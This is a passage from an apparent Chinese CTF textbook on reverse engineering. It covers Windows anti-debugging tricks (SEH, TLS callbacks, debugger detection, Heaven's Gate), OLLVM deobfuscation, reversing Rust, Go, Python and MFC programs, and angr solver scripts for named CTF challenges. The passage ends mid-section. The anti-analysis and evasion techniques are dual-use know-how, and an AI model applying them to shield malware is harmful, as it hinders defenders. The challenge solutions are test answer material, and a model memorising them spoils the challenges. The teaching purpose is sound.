这两条指令之后，栈上有一个 8 字节的 `EXCEPTION_REGISTRATION_RECORD` 结构，通常后面会跟一条类似以下的指令，将构造的结构链接到当前的 SEH 链。

```assembly
MOV FS:[0], ESP
```

此操作使线程信息块（即 TIB，位于线程环境块 TEB 的开头）中的 `ExceptionList` 条目指向新的 `EXCEPTION_REGISTRATION_RECORD` 结构（即新 SEH 链的头部）。当前线程的 TEB 可通过 `FS` 寄存器访问。其线性地址存储在 `FS:[0x18]` 中。TEB 和 TIB 的部分定义如下。

```c
typedef struct _TEB {
    NT_TIB Tib;
    PVOID EnvironmentPointer;
    CLIENT_ID Cid;
    PVOID ActiveRpcHandle;
    // ...
} TEB, *PTEB;

typedef struct _NT_TIB {
    struct _EXCEPTION_REGISTRATION_RECORD *ExceptionList;
    PVOID StackBase;
    PVOID StackLimit;
    PVOID SubSystemTib;
    // ...
} NT_TIB;
```

对于基于异常的反调试技术，我们通常需要配置调试器忽略程序生成的特定异常，以便异常仍由程序本身处理。对于 x64dbg，你可以通过“顶部菜单 → 选项 → 选项 → 异常 → 添加上一个”来忽略最后生成的异常。其他调试器也类似。此外，在 CTF 或实际逆向分析中，我们可能会遇到更复杂的基于异常的反调试方法，例如在 0CTF/TCTF 2020 预选赛中，有一个逆向挑战“J”，其中关键例程内的所有条件跳转指令都被替换为 `INT 3`。一个自注册的异常函数根据 `RFLAGS` 状态和异常地址模拟执行这些条件跳转指令，从而实现反调试和混淆目的。事实上，这种保护方式在壳软件（如 Armadillo）中已使用很长时间，通常被称为“CC 保护”。面对这种保护，我们需要耐心并仔细逆向分析异常处理函数的逻辑，以恢复原始指令。

##### TLS 反调试

线程本地存储（TLS）是一种解决进程中多个线程同时访问全局变量的机制。为了允许开发人员对 TLS 中的数据对象执行一些额外的初始化或销毁，Windows 提供了一种称为 TLS 回调函数的机制。通常，这些回调函数会在程序的 EntryPoint 之前被操作系统调用。由于这种隐蔽性，许多开发人员倾向于在 TLS 回调函数中编写调试器检测代码，以实现反调试目的。我们可以使用 IDA 静态分析程序。IDA 非常擅长识别程序的 TLS 回调函数，然后逆向其反调试逻辑。对于动态调试，以 x64dbg 为例，你可以在“顶部菜单 → 选项 → 首选项 → 事件”中勾选“TLS 回调”复选框，然后调试程序。调试器将在调用 TLS 函数之前暂停，因此我们可以进行进一步分析。

##### 特定调试器检测

反调试技术的一种基本方法是根据其特征检测特定的调试器。例如，我们可以检测是否存在包含“x64dbg”的窗口或名为“x64dbg.exe”的进程，以确定 x64dbg 是否正在运行。`EnumWindows` 等 API 调用常用于此类检测。它们很容易被逆向人员发现，因此很容易被绕过。

还存在一些其他有趣的检测方法，例如：

1.  早期版本的 OllyDbg 使用格式字符串操作处理 `OutputDebugStringA` 发送的字符串，引入了一个漏洞，可被利用直接使调试器崩溃。

2.  早期版本的 OllyDbg 在处理硬件断点的逻辑上存在问题，导致程序主动设置的 `DRx` 在某些场景下被重置，因此我们可以检测到 OllyDbg。

3.  WinDbg 在启动调试时会设置一些调试进程独有的环境变量，例如 `WINDBG_DIR`、`SRCSRV_SHOW_TF_PROMPT` 等。检测这些环境变量的存在可用于检测 WinDbg。

在 CTF 中，当我们遇到类似的可疑方法时，我们应该首先了解它们是如何工作的，然后才能弄清楚如何绕过它们。

##### 架构切换



64 位 Windows 系统仍然可以运行 32 位应用程序。实际上，32 位应用程序运行在`WoW64`上，这是 Windows 提供的一个兼容层，运行在`WoW64`上的应用程序需要进行架构切换。在 64 位 Windows 系统上运行的 32 位应用程序需要在执行系统调用之前完成架构切换。这种切换通常通过`wow64cpu.dll`内部的一个例程完成，该例程通常被称为“天堂之门”。其逻辑非常简单，可以描述如下。

```asm
// x86 asm
push 0x33 // cs:0x33
push x64_insn_addr
retf
```

在实际中，这是通过`fword jmp`完成的，类似于`retf`。同样，要将 CPU 从 64 位执行状态切换回 32 位状态，可以使用以下指令。

```asm
// x64 asm
push 0x23 // cs:0x23
push x86_insn_addr
retfq
```

关于`WoW64`实现的更多细节，感兴趣的读者可以使用搜索引擎查阅。严格来说，这种方法不能被称为反调试技术，但 Windows 中大多数用户态调试器无法跟踪架构切换后的代码，因此我们仍然将其视为一种反调试技术。

我们建议使用`WinDbg(x64)`来调试架构切换指令。在`retf`处设置断点，当断点触发时单步进入，调试器将自动切换到另一个架构。之后，调试器的寄存器、栈、地址空间等会自动适配到 64 位模式。我曾在“Null Pointer”竞赛的一个逆向工程挑战中使用过这类代码。它的名字是`GatesXGame`（https://www.npointer.cn/question.html?id=5）。感兴趣的读者可以练习，学习如何调试它，并捕获 flag。

本节仅列举了 Windows ring3 级别的一些常见且简单的反调试技术。实际上，针对不同的权限级别和不同的操作系统，存在许多不同的反调试技术。当我们在 CTF 比赛或一些实际的逆向工程任务中遇到它们时，不应不知所措。要保持耐心，理解它们的工作原理，然后尝试破解它们。

### 5.5.4 ollvm 简介

`OLLVM`（Obfuscator-LLVM）是一种基于`LLVM`（低级虚拟机）实现的控制流平坦化混淆工具，源自 2010 年的论文《通过控制流平坦化混淆 C++程序》，其主要思想是破坏程序基本块之间的控制关系，并将其交由一个统一的分配器管理。例如，图 5.80 显示了正常程序的控制流图，而图 5.81 显示了控制流平坦化后的控制流图。

![](img/506531_1_En_5_Fig80_HTML.png)

图 5.80

正常程序的控制流图

![](img/506531_1_En_5_Fig81_HTML.png)

图 5.81

控制流平坦化后的控制流图

如图所示，控制流的平坦化非常明显，因为程序的整个执行流程由一个主分配器控制，该分配器在每个基本块结束时根据其当前状态更新状态变量，从而确定下一个要执行的基本块。分配器的结构类似于 VM Handler，要区分两者需要仔细观察控制程序执行流程的关键变量。要解决控制流平坦化混淆，只需提取状态变量，并根据分配器的分配规则进行跟踪，以恢复原始程序的控制流。`OLLVM`反混淆的详细实现可以在`deflat.py`（https://security.tencent.com/index.php/blog/msg/112）和`HexRaysDeob`（https://www.hex-rays.com/blog/hex-rays-microcode-api-vs-obfuscating-compiler/）等开源工具中找到。

这些通用的开源反混淆工具仅处理标准控制流平坦化混淆的一部分，然而，原始的`OLLVM`已于 2017 年停止维护，现有的`OLLVM`修改版本大多由个人维护。

通常，会添加一些新功能或使用新的实现来替代原始版本，例如：（1）添加虚假的状态变量或将基本块之间的控制流关系存储在其他地方以干扰脚本分析；（2）添加许多不会被执行的基本块以使分析更加困难；（3）使用一些特殊的操作系统机制（异常处理、信号机制等）来替代主分配器。

由于这些原因，在实际的逆向工程过程中，我们不能总是指望使用某种通用的反混淆脚本来恢复程序逻辑。更好的方法是为某些关键数据（如 flag）设置内存读写断点，然后定位程序中操作这些关键数据的逻辑，或使用类似 trace 的工具提取程序已执行的基本块，然后重点分析这些基本块的逻辑。当然，如果可能，我们仍然应该尝试编写反混淆脚本以获取程序的精确逻辑并完成解题。

## 5.6 高级编程语言逆向

在 CTF 竞赛中，还有一些其他使用高级语言编写的逆向挑战，例如 Rust、Python、Go、C#等，有时还会涉及一些特定的库，如 MFC。Rust、Go 等是不基于虚拟机的高级语言，而 Python、C#等是基于虚拟机的高级语言。本节将描述它们的分析思路，并解释分析 C++ MFC 程序的一般方法。

### 5.6.1 Rust 和 Go

本节将以 Insomni’hack teaser 2019 的`beginner_reverse`为例，说明如何分析 Rust 程序。当程序用 IDA 加载时（见图 5.82），左侧面板中有一些奇怪的函数名，右侧面板中有一些看起来像`std::rt::lang_start_internal::`的字符串，可以推测这是用某种高级语言编写的程序。在互联网上搜索该字符串，可以获得一些关于 Rust 语言的信息，从而推断出这是一个 Rust 程序。当然，这是在程序有符号的情况下的分析，但如果程序被剥离了符号，你可以在 IDA 中搜索 Rust 字符串，如`main.rs`，来推断程序是否是 Rust 程序。

![](img/506531_1_En_5_Fig82_HTML.png)

图 5.82

IDA 加载 Rust 程序

确定程序使用的语言后，可以使用一些工具来优化 IDA 对程序的分析，以便于分析。GitHub 上发布了一个名为`rust-reversing-helper`的公开脚本工具，其教程可以在 https://kong.re.kr/?p=71 找到。该工具实现了 5 个功能，包括最重要的签名加载，它优化了 Rust 函数的识别，从而减少了分析时间。

`rust-reversing-helper`优化后的结果如图 5.83 所示。你可以看到左侧函数名面板中的函数名已被优化，我们现在可以开始分析了。根据一般经验，我们倾向于分析`std__rt__lang_start_internal`函数。然而，与常规挑战不同，`std__rt__lang_start_internal`是 Rust 的初始化函数，其功能相当于启动函数，而`beginer_reverse__main`函数可以在`call std__rt__lang_start_internal`上方找到，因此在 Rust 中，主函数是作为初始化函数的参数传递的，并在程序初始化后加载和执行。

![](img/506531_1_En_5_Fig83_HTML.png)

图 5.83



##### rust-reversing-helper 优化结果

要继续分析 `beginer_reverse__main`，请参见图 5.84，该函数的逻辑相对直观：在加载一些数据后，程序开始读取输入，但输入数据的位置未知。因此，尽管脚本工具经过了优化，仍然难以完整地恢复程序流程。这里需要手动修复一些识别错误，例如没有参数且没有对其返回值进行赋值的 `read_line()` 函数，这是不可能的。修复方法有很多，例如进行动态调试，在 `read_line()` 处设置断点，观察栈，或分析 `read_line()` 函数以确定它有多少个参数，或者查阅资料进行修复。

![图 5.84 beginer_reverse__main 函数](img/506531_1_En_5_Fig84_HTML.png)

既然我们对如何分析 Rust 有了很好的了解，后续分析就可以用常规的静态和动态分析方法解决，这里不再重复。

以下是以 INCTF2018s ultimateGo 为例目标，展示 Golang 程序逆向的一个例子。图 5.85 显示了它被 IDA 加载后的样子。`start` 函数显然与一般 ELF 程序的 `start` 函数不同，由此可以推断该程序可能不是由常规的 C/C++ 编译器编译的。执行 `strings` 命令，输出程序中包含的可见字符串，很快就能找到一些带有 ".go" 的字符串（见图 5.86），我们可以推断该程序是用 Go 语言编写的。

![图 5.85 Start 函数](img/506531_1_En_5_Fig85_HTML.png)

![图 5.86 程序中包含的可见字符串](img/506531_1_En_5_Fig86_HTML.png)

同样，为了便于分析，Golang 的优化分析脚本工具在 Github 上有 `golang_loader_assist` 和 `IDAGolangHelper`。要使用 `IDAGolangHelper` 恢复函数名，请参见图 5.87。

![图 5.87 使用 IDAGolangHelper 恢复函数名](img/506531_1_En_5_Fig87_HTML.png)

如图所示，函数名已在窗体左侧恢复，右侧可见 `main` 函数。与 Rust 类似，Go 的 `main` 函数作为参数传入并在初始化后执行（见图 5.88）。`off_54A470` 实际上是 `runtime_main`。分析 `runtime_main` 可发现 `main_main` 函数（见图 5.89）。至此，Go 的 `main` 函数已完全定位，然后就可以开始分析 `main` 函数了。

![图 5.88 "main" 函数代码](img/506531_1_En_5_Fig88_HTML.png)

![图 5.89 "main" 函数代码](img/506531_1_En_5_Fig89_HTML.png)

请注意，以 `runtime_`、`fmt_` 等为前缀的函数是 Go 程序的包名，可以从函数名中理解，而以 `main_` 为前缀的函数是程序员自己编写的函数，需要详细分析，后续分析可以使用通用分析方法，这在前面的文章中已经描述过。

总之，无论是 Rust 还是 Golang，这类没有虚拟机的高级语言程序都可以被视为具有高度抽象和一些额外操作的 C 程序，应始终寻找字符串、函数名、符号变量、魔术数字等特征来确定它们所属的语言，以知道需要进行哪些修正。修正后，就可以像分析 C 程序一样进行分析。

### 5.6.2 C# 和 Python

C# 和 Python 是基于虚拟机的高级语言。可执行程序或文件中包含的字节码不是传统汇编指令的机器码，而是其虚拟机指令的字节码，因此不适合使用 IDA 分析此类程序或文件。

`NET Reflector`、`ILSpy/dnSpy`、`Telerik JustDecompile`、`JetBrains dotPeek` 等是分析 C#(.NET) 程序的工具。要分析 C# 程序，只需用这些工具打开它即可获得源代码。当然，这是在 C# 程序未受保护的情况下。对于受保护（加壳）的 C# 程序，需要先使用 `de4dot` 等工具进行脱壳，然后再进行分析。由于 C# 在 CTF 竞赛中不是很常见，我们这里不举例说明，但感兴趣的读者可以自行研究。

在 CTF 竞赛中，Python 的逆向工程通常是对 PYC 文件的逆向分析，PYC 文件是 PY 文件编译后生成的字节码文件；对于一些未混淆的 PYC 文件，Python 的 `uncompyle2` 可以将其还原为 PY 文件；对于混淆的 PYC 文件，如果无法反混淆，则只能分析其虚拟机指令。

以下是 Python 2.7 的一个例子。在分析其虚拟机指令之前，了解 Python 的 `PyCodeObject` 对象非常重要，其定义如下摘录所示。

```c
/* Bytecode object */
typedef struct {
    PyObject_HEAD
    int co_argcount; /* #arguments, except *args */
    int co_kwonlyargcount; /* #keyword only arguments */
    int co_nlocals; /* #local variables */
    int co_stacksize; /* #entries needed for evaluation stack */
    int co_flags; /* CO_..., see below */
    PyObject *co_code; /* instruction opcodes */
    PyObject *co_consts; /* list (constants used) */
    PyObject *co_names; /* list of strings (names used) */
    PyObject *co_varnames; /* tuple of strings (local variable names) */
    PyObject *co_freevars; /* tuple of strings (free variable names) */
    PyObject *co_cellvars; /* tuple of strings (cell variable names) */
    /* The rest doesn't count for hash or comparisons */
    unsigned char *co_cell2arg; /* Maps cell vars which are arguments. */
    PyObject *co_filename; /* unicode (where it was loaded from) */
```

描述如下。

*   `co_nlocals`：代码块中的局部变量数量，包括其位置参数。
*   `co_stacksize`：执行此代码块所需的栈空间大小。
*   `co_code`：从此代码块编译的字节码指令序列，形式为 `PyStringObject`。
*   `co_consts`：`PyTupleObject`，存储代码块中的所有常量。
*   `co_names`：`PyTupleObject`，存储代码块中的所有符号。
*   `co_varnames`：代码块中局部变量名的集合。
*   `co_freevars`：Python 对闭包存储的实现。
*   `co_cellvars`：代码块内嵌套函数引用的局部变量名的集合。
*   `co_filename`：代码块对应的 .py 文件的完整路径。
*   `co_name`：代码块的名称，通常是函数或类名。

`PyCodeObject` 是 Python 中命名空间编译结果的内存表示（命名空间是用独立变量定义的代码块，如函数、类、模块等）。从源代码可以看出，`PyCodeObject` 包含一些重要字段。对于 PYC 文件，除了前 8 个字节的数据（版本号和修改时间），剩下的就是一个大的 `PyCodeObject`。在 Python 中执行以下命令，将读取的二进制数据反序列化为 `PyCodeObject`。

```python
import marshal
code = marshal.loads(data)
```



此处，代码指的是 PYC 文件的`PyCodeObject`。由于 PYC 混淆通常出现在`PyCodeObject`的`co_code`字段中，因此需要提取`co_code`字段的数据并进行反混淆处理。这里的混淆类似于传统汇编指令的混淆，因此反混淆方法本质上与传统汇编指令相同，此处不再赘述。请注意，混淆后的`PyCodeObject`也可能出现在`PyCodeObject`的其他字段中，因此需要迭代搜索`PyCodeObject`的所有可迭代字段。完成 PYC 反混淆后，我们可以尝试使用`uncompyle2`进行反编译。

如果混淆过于复杂，只能分析虚拟机指令，则需要根据对应 Python 版本的字节码表自行反汇编字节码进行分析。

### 5.6.3 C++ MFC

MFC 是微软开发的一个 C++类库，用于支持某些 Windows GUI 程序的运行。MFC 封装了 Windows GUI 繁琐的消息循环和消息处理过程，将消息封装在 C++类中，然后分派给绑定的对象，这使得开发者能够快速编写程序。由于 MFC 的多层封装，逆向分析人员会发现大量的消息处理函数并非直接通过代码引用，而是通过间接方式调用，这对逆向分析人员来说是一个大问题。

MFC 内部存储的消息映射表结构为`AFX_MSGMAP`和`AFX_MSGMAP_ENTRY`，如下所示。

```cpp
struct AFX_MSGMAP {
    const AFX_MSGMAP* (PASCAL* pfnGetBaseMap)();
    const AFX_MSGMAP_ENTRY* lpEntries;
};

struct AFX_MSGMAP_ENTRY {
    UINT nMessage;
    UINT nCode;
    UINT nID;
    UINT nLastID;
    UINT_PTR nSig;
    AFX_PMSG pfn;
};
```

一旦找到`MessageMap`，就可以找到所有的消息处理函数；一旦找到消息处理函数，就可以使用通用的逆向分析技术对其进行分析。下面介绍两种查找`MessageMap`的解决方案。

1.  使用`CWnd`的类和实例方法，动态获取目标窗口的`MessageMap`信息。

`xspy`工具通过将光标拖动到相应的窗口和按钮上，自动解析出消息处理函数。查看`xspy`的源代码，我们可以看到`xspy`的内部原理是向程序注入一个 DLL，然后在注入的 DLL 中钩住窗口的`WndProc`，以获取程序 UI 线程的执行权限。在 MFC 代码中，使用硬编码的现有模式搜索`CWnd::FromHandlePermanent`的地址，找到该函数后，可以使用它将检索到的`hWnd`转换为`CWnd`类的实例。一旦转换为`CWnd`的实例，就可以调用`CWnd`的各种方法，例如`GetMessageMap`等。

2.  使用 IDA 中的交叉引用关系查找。

搜索`CDialog`字符串并找到其交叉引用，在 IDA 中其附近会找到`AFX_MSGMAP`。你也可以使用 IDA 的常量搜索功能，通过搜索按钮的资源 ID 来找到`AFX_MSGMAP_ENTRY`，但由于 MFC 程序通常较大，完成分析需要较长时间，因此`xspy`工具是快速、有针对性地进行分析的更好选择。

## 5.7 现代逆向工程技术

随着高级语言和开发工具链的发展，软件开发变得更加高效，二进制程序也变得更加复杂。对于现代逆向工程，纯手动分析的效率明显较低，因此需要一些自动化分析方法来辅助。

本节介绍两种常见的现代逆向工程技术——符号执行和二进制插桩，并提供相关示例，以帮助读者掌握现代逆向工程的一些基本操作。

### 5.7.1 符号执行

#### 5.7.1.1 符号执行概述

符号执行是一种程序分析技术，它分析程序以获取导致特定代码区域执行的输入。当使用符号执行分析程序时，它使用符号值作为输入，而不是执行程序时通常使用的具体值。当到达目标代码时，分析器获得相应的路径约束，然后使用约束求解器获取将触发目标代码的具体值。在实际环境中，符号执行被广泛用于自动化漏洞挖掘测试过程。在 CTF 中，符号执行非常适合解决各种逆向工程挑战，只需让符号执行引擎自动分析并找到程序执行的正确位置，然后求解所需的输入即可。示例如下。

```c
int y = read_int();
int z = y * 2;
if (z == 12)
    printf("right ");
else
    printf("wrong");
```

很容易分析出，当`read_int`的输入为 6 时，程序将输出`right`，而符号执行引擎会将`y`视为一个未知数，并在符号引擎运行时记录对该未知数执行的操作，最终，程序到达输出正确位置的先决条件是`y*2==12`，满足该条件的输入将通过此表达式求解出来。

#### 5.7.1.2 angr

目前已经有一些现成的符号执行工具，见表 5.7。

**表 5.7**

一些符号执行工具

| 工具 | 适用范围 |
| --- | --- |
| `angr` | x86, x86-64, ARM, AARCH64, MIPS, MIPS64, PPC, PPC64 |
| `S2E` | x86, x86-64, ARM 架构中的用户态和内核态程序。 |
| `BE-PUM` | x86 |
| `Manticore` | x86, x86-64, ARMv7, EVM |

其中，`angr`的适用范围最广（支持的架构最多），非常适合解决 CTF 中那些架构不常见、大多数工具支持不佳的逆向挑战。作为一个开源项目，`angr`的开发也非常高效，虽然速度较慢，但可以适当使用，以帮助选手更快、更轻松地解决一些 CTF 逆向挑战。

请注意，`angr`项目仍然活跃，其 API 在过去几年中变化迅速，许多以前的脚本可能不再有效，因此无法保证本书中的示例代码能在最新版本的`angr`上运行。

`angr`的安装很简单，支持所有主流平台（Windows、Mac、Linux），使用`pip install angr`命令即可。但是，由于`angr`对`z3`做了一些修改，建议在虚拟环境中安装。

目前，最新版本的`angr`主要分为五个模块：主分析器`angr`、约束求解器`claripy`、二进制文件加载器`cle`、汇编翻译器`pyvex`（用于将二进制代码翻译成统一的中间语言）和架构信息数据库`archinfo`（存储大量架构相关信息，用于针对性地处理不同架构）。

`angr`的 API 很复杂，本节将通过一些挑战示例来解释它，以便读者更好地理解如何使用它。

1.  defcamp_r100

`defcamp_r100`程序本身相对简单；主要逻辑是从输入读取一个字符串，然后进入`sub_4006FD`函数进行验证，见图 5.90。在`sub_4006FD`函数中，作者实现了一个简单的检查逻辑，如图 5.91 所示。

![图 5.90](img/506531_1_En_5_Fig90_HTML.png)

**图 5.90**

调用"sub_4006FD"的代码

![图 5.91](img/506531_1_En_5_Fig91_HTML.png)

**图 5.91**

"sub_4006FD"代码



首先，让我们来看一下官方给出的示例代码。

```python
import angr

def main():
    p = angr.Project("r100")
    simgr = p.factory.simulation_manager(p.factory.full_init_state())
    simgr.explore(find=0x400844, avoid=0x400855)
    return simgr.found[0].posix.dumps(0).strip(b'\0\n')

def test():
    assert main().startswith(b'Code_Talkers')

if __name__ == '__main__':
    print(main())
```

首先，`angr.Project` 加载待分析的程序，然后脚本使用 `p.factory.simulation_manager` 创建一个 `simulation_manager`，它传入一个 `SimState` 作为初始状态。该状态包含程序的寄存器、内存、执行路径等信息。创建时通常使用以下三种状态。

*   `blank_state(**kwargs)`：返回一个未初始化的状态，这种情况下你需要手动设置入口地址以及自定义参数。

*   `entry_state(**kwargs)`：返回程序入口地址处的状态，这是默认使用的状态。

*   `full_init_state(**kwargs)`：类似于 `entry_state(**kwargs)`，但在执行到达入口点之前，调用应该为每个库调用初始化函数。

设置好状态后，我们需要让 angr 按照我们的意愿执行到目标位置。这个挑战的目标是让程序在 `0x400844` 处输出字符串 "Nice"，因此我们需要将这个地址填入 `find` 参数，引擎在到达该地址时会返回结果。而地址 `0x400855` 输出的 "Incorrect password!" 显然是需要规避的，所以你需要在 `avoid` 参数中指明这个地址，这样符号执行引擎在到达此地址时会忽略这条路径，不进行计算。这样，我们就可以使用 `explore` 方法找到一条通往目标位置的路径。（注意：`find` 和 `avoid` 参数都可以传入数组，例如 `find=[0xaaa,0xbbb]`，`avoid=[0xccc, 0xddd]`）。

当 `explore` 方法返回时，你可以通过 `found` 属性获取符号执行引擎找到的路径，这是一个存储所有找到路径的列表。当然，`found` 列表也可能为空，这意味着 angr 未能找到通往目标地址的路径，此时应检查脚本。

在示例代码中，我们使用 `simgr.found[0]` 获取了一条通往目标的路径，它返回 `SimState` 类型的数据，代表程序在此刻的一个状态。你可以从这个变量获取程序在此刻的所有上下文，包括寄存器（例如 `simgr.found[0].regs.rax`）、内存（例如 `simgr.found[0].mem[0x400610].byte`）等等。然而，我们最关心的是获取程序执行到此位置时的输入。如图 5.90 所示，程序从标准输入获取用户输入，因此自然地，我们也应该从标准输入获取我们的输入。`SimState` 中的 `POSIX` 代表程序从 POSIX（可移植操作系统接口）规范定义的接口获取的数据，包括环境变量、命令行参数、标准输入和输出数据。来自标准输入的数据（POSIX 规定标准输入的文件描述符为 0）可以通过 `posix.dumps(0)` 方法轻松获取。类似地，使用 `posix.dumps(1)`，你可以查看标准输出的内容（POSIX 规定标准输出的文件描述符为 1），程序的输出应该就是字符串 "Enter the password:"。

一旦我们理解了基本用法，就可以对示例代码进行一些改进。

首先，你可以在加载待分析的应用程序时添加 `auto_load_libs` 来阻止 angr 自动加载和分析依赖的库函数。

```python
p = angr.Project("r100", auto_load_libs=False)
```

如果 `auto_load_libs` 设置为 `True`（默认值为 `True`），那么 angr 会自动加载依赖库并进行分析，直到库函数被调用，这会增加分析开销。如果设置为 `False`，那么当函数被调用时，程序将返回一个无约束的符号值。在这种情况下，由于程序仅使用 libc 中的函数，而 angr 已对此进行了专门优化，因此不需要加载 libc 库。

然后，可以指定程序从 `main` 函数开始执行，从而避免 angr 重复执行程序中那些耗时且对挑战核心验证算法无效的初始化操作。我们可以使用 `blank_state` 代替 `entry_state`，它允许我们手动指定起始地址，并在参数 `0x4007E8` 中指定 `main` 函数的地址。

```python
state = p.factory.blank_state(addr=0x4007E8)
```

但是，没有库的情况下如何实现 `printf` 和 `scanf` 等函数呢？Angr 提供了一个接口来钩住这些库函数以实现其对应的功能。

`printf` 函数不影响程序的分析，所以你可以让它直接返回。angr 中有几个预实现的库函数，你可以在 `angr/procedures` 中看到，我们让函数返回 `['stubs']['ReturnUnconstrained']`。

```python
p.hook_symbol('printf', angr.SIM_PROCEDURES['stubs']['ReturnUnconstrained'](), replace=True)
```

其中 `replace=True` 表示替换之前的 Hook，因为 angr 的 `SIM_PROCEDURES` 已经实现了一些 libc 函数，angr 会自动将一些符号钩入已实现的函数。

在这个程序中，`fgets` 函数从标准输入获取输入并存储到 `rdi` 寄存器指向的内存地址，因此可以用同样的方式钩住 `fgets` 函数。要实现钩子函数，你需要从 `angr.SimProcedure` 派生一个类并重写 `run` 方法。我们可以通过验证函数的循环次数来确定 flag 的长度是 12，因此在我们的函数实现中，只需将 12 字节的输入放入 `rdi`（第一个参数）指向的内存地址即可。

```python
class my_fgets(angr.SimProcedure):
    def run(self, s, num, f):
        simfd = self.state.posix.get_fd(0)
        data, real_size = simfd.read_data(12)
        self.state.memory.store(s, data)
        return 12

p.hook_symbol('fgets', my_fgets(), replace=True)
```

我们的 `fgets` 函数获取模拟的标准输出，然后手动从标准输入读取 12 个字符，将读取的数据放入第一个参数指向的内存地址，然后直接返回 12（读取的字符数）。

设置好这两个函数后，就可以开始符号执行了。

```python
simgr = p.factory.simulation_manager(state)
f = simgr.explore(find=0x400844, avoid=0x400855)
```

在同一台计算机上，官方脚本示例运行时间为 5.274 秒，而优化后的脚本运行时间为 1.641 秒。如你所见，仅仅是指定入口地址和重写两个库函数，就使得 angr 的执行速度大大加快。在实际解题中，如果我们有针对性地优化脚本，就能获得良好的效果。

##### baby-re (DEFCON 2016 quals)

在这个挑战中，`scanf` 函数被连续调用 12 次，从标准输入获取数字，存储到一个整数数组中，最后进入 `CheckSolution` 来检查数据，见图 5.92。

![Fig. 5.92](img/506531_1_En_5_Fig92_HTML.png)

*图 5.92 挑战代码*

从图 5.93 所示的控制流图可以看出，这个函数非常庞大，无法使用 IDA 的 "F5" 功能进行分析。

![Fig. 5.93](img/506531_1_En_5_Fig93_HTML.png)

*图 5.93 CheckSolution 函数控制流图*



让我们加载程序，并将起始地址设置为 `main` 函数开始的地址。

```python
p = angr.Project('./baby-re', auto_load_libs=False)
state = p.factory.blank_state(addr = 0x4025E7)
```

同样，我们不希望引擎在 `printf` 和 `fflush` 这两个对分析程序关键算法没有帮助的函数上浪费时间，所以让它们直接返回。

```python
p.hook_symbol('printf', angr.SIM_PROCEDURES['stubs']['ReturnUnconstrained'](), replace=True)
p.hook_symbol('fflush', angr.SIM_PROCEDURES['stubs']['ReturnUnconstrained'](), replace=True)
```

函数 `scanf` 每次使用 `"%d"` 时会从标准输入获取一个整数，所以让 `scanf` 函数将 4 字节的数据放入对应参数所指向的地址。

```python
class my_scanf(angr.SimProcedure):
    def run(self, fmt, des):
        simfd = self.state.posix.get_fd(0)
        data, real_size = simfd.read_data(4)
        self.state.memory.store(des, data)
        return 1

p.hook_symbol('__isoc99_scanf', my_scanf(), replace=True)
```

然后运行。

```python
s = p.factory.simulation_manager(state)
s.explore(find=0x4028E9, avoid=0x402941)
print(s.found[0].posix.dumps(0))
```

过了一段时间，程序确实顺利输出了 flag，但耗时较长，因此我们可以继续尝试优化脚本。

`angr` 中有许多额外的设置在官方文档中并未详细描述，例如 `angr/sim_options.py` 文件中的 `LAZY_SOLVES`，其描述为“停止 SimRun 检查后继状态的可满足性”，这意味着在运行时不会实时检查当前条件是否可能成功到达目标位置。这虽然无法防止某些不可满足的情况发生，但确实能显著加快脚本执行速度。使用以下语句启用 `LAZY_SOLVES` 选项。

```python
s.one_active.options.add(angr.options.LAZY_SOLVES)
```

启用此选项前，脚本运行耗时 74.102 秒；启用后，耗时 8.426 秒，差异巨大。在 `angr` 的早期版本中，此选项默认开启，但在较新版本中默认关闭。在大多数情况下，开启此选项可以提高脚本效率。

此外，还有其他可以优化的地方吗？可以观察到，程序之前的许多操作是逐个获取输入，这相对耗时。如果能将输入直接放入内存，然后从调用 `CheckSolution` 的地址（`0x4028E0`）开始执行，或许可以节省逐个获取输入的时间。

`angr` 对标准输入和文件系统的模拟使得完全自动化创建符号变量变得容易。然而，由于标准输入和文件系统等流对象无法简单推断输入长度，`angr` 往往需要很长时间尝试不同长度来求解。由于 `angr` 中某些特定输入函数（如 `scanf`）的处理不当，求解器可能无法正常工作，甚至报告无解，因此有时我们需要通过 `angr` 中的 `claripy` 模块手动构造输入。`Claripy` 是对 `z3` 等符号求解器引擎的封装，因此可以像原生 `z3` 一样使用。`claripy.BVS()` 可以直接创建符号变量，类似于 `z3` 中的 `BitVec`，第一个参数是变量名，第二个参数是位数。因此，我们可以用以下代码创建用户输入。

```python
p = angr.Project('./baby-re', auto_load_libs = False)
state = p.factory.blank_state(addr = 0x4028E0)
flag_chars = [claripy.BVS('flag_%d' % i, 32) for i in range(13)]
```

然后将这些变量放入它们对应的内存地址，为方便起见，直接放入 `rsp` 指向的内存地址（别忘了最后传递参数）。

```python
for i in xrange(13):
    state.mem[state.regs.rsp+i*4].dword = flag_chars[i]
state.regs.rdi = state.regs.rsp
s = p.factory.simulation_manager(state)
s.one_active.options.add(angr.options.LAZY_SOLVES)
s.explore(find = 0x4028E9, avoid = 0x402941)
```

手动设置符号变量后，你不能直接转储标准输入来获取正确的输入，但 `angr` 的求解器直接提供了一个 `eval` 函数来获取符号变量的对应值。

```python
flag = ''.join(chr(s.one_found.solver.eval(c)) for c in flag_chars)
print(flag)
```

完成这些操作后，我们成功将脚本运行时间从 8.461 秒优化到了 7.933 秒。

##### 3. sakura (Hitcon 2017)

这个挑战与前两个挑战大同小异，但在验证输入后直接输出 flag。不幸的是，如果你直接将这个程序加载到 `angr` 中并进行探索，脚本在运行很长时间并消耗大量资源后会被系统终止。这需要一些优化。同时，由于验证函数过大，你需要增加 IDA 中节点数量的限制才能看到控制流图，见图 5.94。

![IDA options window](img/506531_1_En_5_Fig94_HTML.png)

图 5.94

初始化操作之后，每一步的验证都非常相似，见图 5.95，右侧是一个循环，循环结束时进行判断，如果不相等，则将 `rbp+var_1E49` 赋值为 0，见图 5.96。

![Control flow graph](img/506531_1_En_5_Fig95_HTML.png)

图 5.95

![Control flow graph](img/506531_1_En_5_Fig96_HTML.png)

图 5.96

在函数末尾，`rbp+var_1E49` 直接作为返回值返回给上层函数，见图 5.97。那么，所有将 0 赋值给 `rbp+var_1E49` 的操作都应该是 flag 错误的标志，这些地方应该被 `angr` 避开。

![Control flow graph](img/506531_1_En_5_Fig97_HTML.png)

图 5.97

然而，函数中对此内存地址执行了许多操作，可以使用 `idapython` 提取出来。

```python
import idc
p = 0x850
end = 0x10FF5
addr = []
while p <= end:
    asm = idc.GetDisasm(p)
    if asm == 'mov [rbp+var_1E49], 0':
        addr.append(p+0x400000)
    p = idc.NextHead(p)
print(addr)
```

虽然这个程序启用了 PIE 保护，但在 `angr` 中程序的基地址固定为 `0x400000`，因此提取时应该加上这个值。

最后，添加以下步骤并直接运行。

```python
